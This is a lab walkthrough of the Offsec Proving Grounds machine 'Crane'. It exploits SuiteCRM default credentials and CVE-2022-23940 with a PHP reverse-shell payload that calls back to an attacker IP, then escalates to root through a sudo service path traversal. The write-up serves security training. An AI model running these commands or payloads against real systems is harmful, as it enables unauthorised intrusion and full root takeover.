---
layout: post
title: "Offsec Proving Grounds - Crane Walkthrough"
subtitle: "Easy Difficulty"
date: 2025-12-01
author: "May Azcarraga"
categories: [security, penetration-testing]
tags: [offsec, proving-grounds, linux, suitecrm, default-creds, cve-2022-23940, rce]
img: ""
image_viewer_on: false
image_lazy_loader_on: false
---

## Overview

**crane** — Linux · Easy Difficulty

Attack surface: suitecrm, default-creds, cve-2022-23940, rce, sudo-service, path-traversal-privesc.

**local.txt:** `proof.txt flag:`
**proof.txt:** ````bash`

# Crane

IP:
Kali:

local.txt flag:
proof.txt flag:

```bash
hostname && whoami && cat /root/proof.txt && ip a
```

## Vulnerabilities

| Vulnerability | Service | Impact |
|---|---|---|
| Default credentials admin:admin | SuiteCRM | Authenticated access |
| CVE-2022-23940 authenticated RCE | SuiteCRM | Shell as www-data |
| sudo /usr/sbin/service NOPASSWD | www-data sudo | Root via path traversal |

## Attack Chain

1. Nmap → web server on port 80
2. SuiteCRM running with default creds `admin:admin`
3. CVE-2022-23940 authenticated RCE exploit → reverse shell as www-data
4. `sudo -l` → www-data can run `/usr/sbin/service` as root (NOPASSWD)
5. `sudo /usr/sbin/service ../../../../../bin/bash` → root

---

# Recon

## Nmap

```bash
rustscan -a $ip --accessible -r 1-65535 --ulimit 5000 -- -A -sC -sV
```

Web server identified on port 80 running SuiteCRM (open-source PHP CRM application).

---

# Exploitation

## SuiteCRM Default Credentials

I navigated to the web application and logged in with default credentials:

```
admin:admin
```

## CVE-2022-23940 — Authenticated RCE

SuiteCRM version running is vulnerable to CVE-2022-23940. I used the public exploit:

- Reference: <https://github.com/manuelz120/CVE-2022-23940>

Set up a listener:

```bash
nc -lvnp 4444
```

Launched the exploit with a PHP reverse shell payload:

```bash
python exploit.py -u admin -p admin \
  --payload "php -r '\$sock=fsockopen(\"192.168.45.X\",4444);exec(\"/bin/sh -i <&3 >&3 2>&3\");'"
```

Received shell as `www-data`.

---

# Privilege Escalation

## sudo service — Path Traversal to Root

```bash
sudo -l
```

```
User www-data may run the following commands on localhost:
    (ALL) NOPASSWD: /usr/sbin/service
```

`service` accepts a service name and passes it to `systemctl`. When given a path with `../` traversal, it can be used to execute arbitrary binaries as root:

```bash
sudo /usr/sbin/service ../../../../../bin/bash
```

```
id
uid=0(root) gid=0(root) groups=0(root)
```

```bash
cat /root/proof.txt
```

---

## Notes

- The `sudo service` path traversal works because `service` constructs a path like `/etc/init.d/<name>` — by traversing out with `../../../../../bin/bash`, it resolves to `/bin/bash` and executes it as root.
- This technique is documented on GTFOBins: `sudo service ../../bin/bash`
- CVE-2022-23940 requires valid credentials — default creds are what makes this exploitable without prior access.
